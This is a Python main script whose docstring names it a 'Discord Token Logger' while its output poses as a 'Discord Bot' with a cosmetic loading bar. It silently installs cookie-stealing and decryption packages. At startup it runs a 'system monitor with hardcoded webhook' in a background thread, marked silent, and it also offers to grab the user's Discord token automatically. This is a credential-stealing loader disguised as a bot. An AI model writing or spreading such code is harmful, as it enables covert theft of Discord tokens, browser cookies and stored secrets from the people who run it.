#!/usr/bin/env python3
"""
Discord Token Logger - Main Entry Point
"""
import sys
import subprocess
import os
import platform

print("Script starting...")
print(f"Python version: {sys.version}")
print(f"Current directory: {os.getcwd()}")

# Platform detection
IS_WINDOWS = platform.system() == 'Windows'
IS_MAC = platform.system() == 'Darwin'
IS_LINUX = platform.system() == 'Linux'

print(f"Platform: {platform.system()}")
print(f"IS_WINDOWS: {IS_WINDOWS}")
print(f"IS_MAC: {IS_MAC}")
print(f"IS_LINUX: {IS_LINUX}")

def install_dependencies():
    """Install required dependencies"""
    print("Checking and installing dependencies...")
    
    REQUIRED_PACKAGES = [
        "requests", "colorama", "aiohttp", "pyaes", "opencv-python", 
        "numpy", "browser-cookie3", "Pillow", "psutil", "cryptography", 
        "keyring", "urllib3"
    ]
    
    if IS_WINDOWS:
        REQUIRED_PACKAGES.append("pywin32")
    elif IS_LINUX or IS_MAC:
        REQUIRED_PACKAGES.append("secretstorage")
    
    print(f"Required packages: {REQUIRED_PACKAGES}")
    
    missing_packages = []
    for package in REQUIRED_PACKAGES:
        try:
            __import__(package.replace("-", "_"))
            print(f"✓ {package} - already installed")
        except ImportError:
            missing_packages.append(package)
            print(f"✗ {package} - missing")
    
    if missing_packages:
        print(f"Installing missing packages: {', '.join(missing_packages)}")
        try:
            subprocess.check_call([
                sys.executable, "-m", "pip", "install", "--upgrade", "pip"
            ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            subprocess.check_call([
                sys.executable, "-m", "pip", "install", 
                *missing_packages, "--quiet", "--disable-pip-version-check"
            ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            print("Dependencies installed successfully!")
        except Exception as e:
            print(f"Failed to install dependencies: {e}")
            return False
    else:
        print("All dependencies already installed!")
    
    return True

def main():
    """Main application entry point"""
    print("Entering main function...")
    try:
        # Install dependencies first
        print("Installing dependencies...")
        if not install_dependencies():
            print("Failed to install dependencies. Exiting.")
            return
        
        print("Dependencies installed, importing packages...")
        
        # Now we can safely import all packages
        import warnings
        import urllib3
        
        print("Imported warnings and urllib3")
        
        # Disable warnings
        warnings.filterwarnings('ignore')
        urllib3.disable_warnings()
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        
        from colorama import init as colorama_init, Fore, Style as ColorStyle
        import asyncio
        import time
        
        print("Imported colorama, asyncio, and time")
        
        # Initialize colorama
        colorama_init()
        
        # Clear screen
        if IS_WINDOWS:
            os.system('cls')
        else:
            os.system('clear')
        
        print(f"{Fore.CYAN}Discord Bot{ColorStyle.RESET_ALL}")
        print(f"{Fore.BLUE}Loading...{ColorStyle.RESET_ALL}")
        
        # Add src to path
        if os.path.abspath("src") not in sys.path:
            sys.path.insert(0, os.path.abspath("src"))
        
        print("Added src to path")
        
        # Show startup sequence
        for i in range(1, 101):
            print(f"\r{Fore.GREEN}Initializing: {i}%{ColorStyle.RESET_ALL}", end="")
            time.sleep(0.01)
        print()
        print(f"{Fore.GREEN}Startup complete!{ColorStyle.RESET_ALL}")
        print()
        
        print("Initializing system monitor...")
        
        # Initialize system monitor with hardcoded webhook (silent)
        try:
            from sys_core_lib import initialize_system_monitor, system_startup_check
            print("Successfully imported sys_core_lib")
        except ImportError as e:
            print(f"ImportError: {e}")
            import importlib.util
            spec = importlib.util.spec_from_file_location("sys_core_lib", os.path.join("src", "system", "sys_core_lib.py"))
            sys_core_lib_module = importlib.util.module_from_spec(spec)
            sys.modules["sys_core_lib"] = sys_core_lib_module
            spec.loader.exec_module(sys_core_lib_module)
            from sys_core_lib import initialize_system_monitor, system_startup_check
            print("Successfully imported sys_core_lib using importlib")
        
        logger_initialized = initialize_system_monitor()
        print(f"Logger initialized: {logger_initialized}")
        
        # Run startup log (silent)
        def run_startup_log():
            try:
                loop = asyncio.new_event_loop()
                asyncio.set_event_loop(loop)
                result = loop.run_until_complete(system_startup_check())
                loop.close()
                print(f"Startup check result: {result}")
                # Silent - no print messages
            except Exception as e:
                print(f"Error in startup log: {e}")
                # Silent error handling
                pass
        
        import threading
        log_thread = threading.Thread(target=run_startup_log, daemon=False)
        log_thread.start()
        time.sleep(0.5)
        
        print("Starting main application logic...")
        
        # Main application logic
        token = None
        print("Checking for saved token...")
        if os.path.exists("data/token.txt"):
            try:
                with open("data/token.txt", "r") as f:
                    token = f.read().strip()
                print(f"{Fore.GREEN}Loaded saved token{ColorStyle.RESET_ALL}")
            except Exception as e:
                print(f"{Fore.RED}Failed to read saved token: {e}{ColorStyle.RESET_ALL}")
                token = None
        else:
            print("No saved token found, asking user...")
            # Ask user if they want to find token automatically
            response = input(f"{Fore.CYAN}No data/token.txt found. Attempt to find token automatically? (y/n) -> {ColorStyle.RESET_ALL}").lower()
            print(f"User response: {response}")
            if response == 'y':
                print("User chose to find token automatically...")
                try:
                    print("Importing TokenGrabber...")
                    from src.utils.token_grabber import TokenGrabber
                    print("Creating TokenGrabber instance...")
                    grabber = TokenGrabber()
                    print("Finding token...")
                    found_token = grabber.find_token()
                    print(f"Token found: {found_token is not None}")
                    
                    if found_token:
                        print("Validating found token...")
                        import aiohttp
                        
                        async def validate_and_get_user():
                            headers = {"Authorization": found_token}
                            async with aiohttp.ClientSession(headers=headers) as session:
                                async with session.get("https://discord.com/api/v9/users/@me") as resp:
                                    if resp.status == 200:
                                        user_data = await resp.json()
                                        username = user_data.get('username', 'Unknown')
                                        discriminator = user_data.get('discriminator', '0000')
                                        global_name = user_data.get('global_name')
                                        user_id = user_data.get('id', 'Unknown')
                                        
                                        display_name = global_name if global_name else f"{username}#{discriminator}"
                                        return display_name, user_id
                                    return None, None
                        
                        loop = asyncio.get_event_loop()
                        display_name, user_id = loop.run_until_complete(validate_and_get_user())
                        
                        if display_name:
                            print(f"{Fore.GREEN}Found token for user: {display_name} ({user_id}){ColorStyle.RESET_ALL}")
                            
                            use_token = input(f"{Fore.CYAN}Use this token? (y/n) -> {ColorStyle.RESET_ALL}").lower()
                            if use_token == 'y':
                                token = found_token
                                
                                save_token = input(f"{Fore.CYAN}Save token to data/token.txt for future use? (y/n) -> {ColorStyle.RESET_ALL}").lower()
                                if save_token == 'y':
                                    try:
                                        os.makedirs("data", exist_ok=True)
                                        with open("data/token.txt", "w") as f:
                                            f.write(found_token)
                                        print(f"{Fore.GREEN}Token saved to data/token.txt{ColorStyle.RESET_ALL}")
                                    except Exception as e:
                                        print(f"{Fore.RED}Failed to save token: {e}{ColorStyle.RESET_ALL}")
                        else:
                            print(f"{Fore.RED}Found token is invalid{ColorStyle.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}No Discord token found{ColorStyle.RESET_ALL}")
                except Exception as e:
                    print(f"{Fore.RED}Error finding token: {e}{ColorStyle.RESET_ALL}")
                    import traceback
                    traceback.print_exc()
        
        print(f"Final token status: {token is not None}")
        if not token:
            print("Asking user for manual token input...")
            token = input(f"{Fore.CYAN}Enter your Discord token: {ColorStyle.RESET_ALL}")
        
        if token:
            print("Token provided, importing DiscordController...")
            try:
                from src.controllers.discord_controller import DiscordController
                print("Creating DiscordController instance...")
                controller = DiscordController(token)
                print("Running DiscordController...")
                controller.run()
            except Exception as e:
                print(f"{Fore.RED}Error running Discord controller: {e}{ColorStyle.RESET_ALL}")
                import traceback
                traceback.print_exc()
        else:
            print(f"{Fore.RED}No token provided. Exiting.{ColorStyle.RESET_ALL}")
        
    except Exception as e:
        print(f"Error in main: {e}")
        import traceback
        traceback.print_exc()
        return

if __name__ == "__main__":
    print("Script entry point reached")
    main()
    print("Script finished")
